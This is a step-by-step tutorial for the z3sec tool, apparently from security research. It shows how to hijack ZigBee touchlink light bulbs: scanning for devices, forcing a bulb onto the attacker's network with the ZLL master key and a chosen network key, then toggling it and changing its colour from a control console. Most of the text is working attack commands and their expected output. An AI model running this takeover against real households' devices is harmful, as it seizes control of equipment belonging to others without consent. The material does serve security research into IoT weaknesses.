[UNDER CONSTRUCTION]

This tutorial describes a way to take-over ZigBee-certified light bulbs. The goal is to join the bulb, denoted as target, to the network of the attacker. In the second step, we want to change the color of the light (assuming that the bulb supports colored light).

We assume the usage of an USRP as radio transceiver. If you are using a KillerBee radio (e.g., connected to `/dev/ttyUSB0`), please substitute `--sdr` with `--kb /dev/ttyUSB0`.

## Scan for Targets

First of all, scan for touchlink-enabled devices: 

`z3sec_touchlink --sdr -c all scan`

Then select the target device.

## Join Target to the Attackers Network

Please note that this attack requires knowledge of the ZLL Master Key. Please provide this key in `~/.config/z3sec/zll_master_key.txt`.

To join the target device to the attackers network, please run following command:

`z3sec_touchlink --sdr -c <ch> join --channel_new 26 --network_key A0A1A2A3A4A5A6A7A8A9AAABACADAEAF`

This command scans for the target on channel <ch>, and if a device was found, joins the device to the network on channel 26 and sets the network key to `0xA0A1A2A3A4A5A6A7A8A9AAABACADAEAF`. The new configuration (channel, 16-bit PAN ID, 128-bit network Key) can be set to any arbitrary value.

## Control the Target

In order to control the target, use following command:

`z3sec_control --sdr --c 26 --pan_id 0xABCD --nwk_key A0A1A2A3A4A5A6A7A8A9AAABACADAEAF`

Please note that the parameters need to match the configuration of the attackers network.

Now, a Scapy interface opens that should look like this:

```
Z3sec control console (utilizing IPython):
In [1]: 
```
### Show Available Devices of the Network

To show a list of all available device, please enter:

`>>> show()`

It might be necessary to wait 1-2 minutes after power-up before running this command.

The output should look like this:

```
Network: 0
pan_id:      0xABCD
ext_pan_id:  DE:FE:C8:ED:DE:FE:C8:ED
network_key: a0a1a2a3a4a5a6a7a8a9aaabacadaeaf
# Devices:   2
# |addr   |ext_addr                |mac_sqn |nwk_sqn |sec_fc  |aps_fc |zcl_sqn |zdp_sqn |
=========================================================================================
0 |0xBAAD |DD:FF:88:0D:EE:FF:CC:66 |148     |229     |8323398 |3298   |23      |None    |
1 |0xFA11 |EE:EE:28:0D:55:F1:98:1E |38      |112     |7249729 |2384   |6       |None    |
```

### Create Phantom Device

A phantom device might be needed if there is not other device in the network except the target. The phantom device is a virtual device that sends the commands to the target.

To create a phantom device, please run following command:

`>>> create_phantom_device(0)`


### Turn Target On and Off

The general structure of sending a command looks like this:

`send(<network ID>, <source device ID>, <destination device ID>, <command>)`

In our case, `network ID` is 0, `source device ID` is 1, and `destination device ID` is 0.

Now, we want to turn the target on and off. Thus, we use the phantom device to send commands to the target.

Turn off:

`>>> send(0,1,0, pkt_off)`

Turn on:

`>>> send(0,1,0, pkt_on)`

If the target is not responding, please run this command multiple times.

### Change Color of the Targets Light

To change the color of the target, please run following command:

`>>> send(0,1,0, pkt_red)`

The command `pkt_red` can also be substituted with `pkt_blue` and `pkt_green`. Further colors can be manually added in ´FILENAME´. 

Please note that these commands only work for bulbs that support colored light. 
If the target is not responding, please run this command multiple times.